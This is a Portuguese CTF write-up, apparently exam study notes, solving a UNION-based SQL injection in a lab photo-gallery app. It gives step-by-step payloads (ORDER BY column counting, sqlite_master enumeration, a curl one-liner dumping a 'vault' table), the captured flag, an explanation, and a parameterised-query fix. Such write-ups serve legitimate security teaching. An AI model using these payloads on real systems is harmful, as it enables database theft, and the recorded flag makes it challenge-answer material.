# sqli3 — PhotoVault: UNION com 4 colunas no `/photo/<id>`

| | |
|---|---|
| Tipo | sqli |
| Alvo | `http://sqli3.chal.deti:8032` |
| CWEs dados | CWE-89 (SQL Injection) |
| Dicas dadas | "Every frame has a number. Numbers line up in the dark. Count the columns." (dificuldade: medium) |
| Flag | `flag{51b7d7fabc38aa9a99df212de2fbff82}` |

## TL;DR (para o exame)

O id da foto no caminho (`/photo/1`) entra na query sem aspas. `ORDER BY` → 4 colunas, a página
mostra as colunas 3 e 4. SQLite. `UNION SELECT` com `sqlite_master` → tabela `vault` → coluna
`secret` → flag:
`/photo/0 UNION SELECT 1,2,3,group_concat(secret) FROM vault--`

## Como reconhecer

- "Every frame has a number" = cada foto tem um id numérico no URL (`/photo/1`) → o ponto de injeção.
- "Count the columns" = UNION: primeiro contar as colunas da query original.
- "Numbers line up" = a nossa linha alinha-se com as colunas dele (mesmo número de colunas).
- "in the dark" = a tabela escondida que a app nunca mostra (`vault`).
- A página mostra o resultado da query (título/descrição da foto) → dá para ler dados → UNION.

## Passo a passo

1. A query do servidor é algo como `SELECT … FROM photos WHERE id = <id>`. Contexto numérico:
   não precisa de `'`.
2. Contar as colunas:
   ```
   /photo/1 ORDER BY 1--   … /photo/1 ORDER BY 4--   → normal
   /photo/1 ORDER BY 5--                             → erro   ⇒ 4 colunas
   ```
3. Ver que colunas aparecem na página (`0` = nenhuma foto, só aparece a nossa linha):
   ```
   /photo/0 UNION SELECT 'c1','c2','c3','c4'--      → aparecem c3 e c4
   ```
4. Qual a base de dados (na coluna visível):
   ```
   /photo/0 UNION SELECT 1,2,3,sqlite_version()--   → versão ⇒ SQLite
   ```
5. Tabelas (`sqlite_master` = lista interna de tabelas do SQLite):
   ```
   /photo/0 UNION SELECT 1,2,3,group_concat(name) FROM sqlite_master WHERE type='table'--   → … vault
   ```
6. Colunas da `vault` (o `CREATE TABLE` mostra-as):
   ```
   /photo/0 UNION SELECT 1,2,3,sql FROM sqlite_master WHERE name='vault'--   → … secret …
   ```
7. Ler o segredo:
   ```
   /photo/0 UNION SELECT 1,2,3,group_concat(secret) FROM vault--   → flag
   ```

## Payload / exploit final

```bash
export T=http://sqli3.chal.deti:8032
curl -s "$T/photo/0%20UNION%20SELECT%201,2,3,group_concat(secret)%20FROM%20vault--" | grep -o 'flag{[^}]*}'
# ou automático (conta colunas, encontra a visível, lista tabelas / corre a query):
python scripts/sqli/union_dump.py "$T/photo/{}" --tables --dbms sqlite
python scripts/sqli/union_dump.py "$T/photo/{}" --dbms sqlite --query "SELECT group_concat(secret) FROM vault"
```
(no caminho do URL os espaços têm de ir como `%20`; a barra de endereço do browser faz isso sozinha)

## Porque funciona

O servidor cola o id na query: `SELECT … FROM photos WHERE id = ` + id. Com o payload fica:
```sql
SELECT id, title, file, description FROM photos WHERE id = 0
UNION SELECT 1,2,3,group_concat(secret) FROM vault --
```
`UNION` junta os resultados de dois `SELECT` numa só lista de linhas (têm de ter o mesmo número de
colunas, daí contar com `ORDER BY`). Como não há foto 0, só a nossa linha volta, e a página
imprime-a como se fosse uma foto. Um `SELECT` pode devolver qualquer expressão (`sqlite_version()`,
`group_concat(...)`), não só colunas, por isso a coluna visível mostra o que lá pusermos.

## Correção

Queries parametrizadas: `cursor.execute("SELECT … FROM photos WHERE id = ?", (photo_id,))`. Além
disso validar o tipo (a rota só aceita inteiros: `/photo/<int:id>` em Flask) e não mostrar erros da BD.

## Becos sem saída / notas

- Com `/photo/1 UNION …` a foto real vem primeiro e a página pode mostrar só essa → usar `0` (ou `-1`).
- `UNION` com o número errado de colunas dá erro (`SELECTs to the left and right of UNION do not
  have the same number of result columns`).
- Só as colunas 3 e 4 aparecem; pôr dados nas colunas 1/2 não mostra nada.
- `SELECT` não é só para tabelas: `SELECT sqlite_version()` calcula uma função e devolve o valor.

## Notas relacionadas

- [union-based](../../../../06-sqli/union-based.md)
- [detection](../../../../06-sqli/detection.md)
- [dbms-cheatsheet](../../../../06-sqli/dbms-cheatsheet.md)
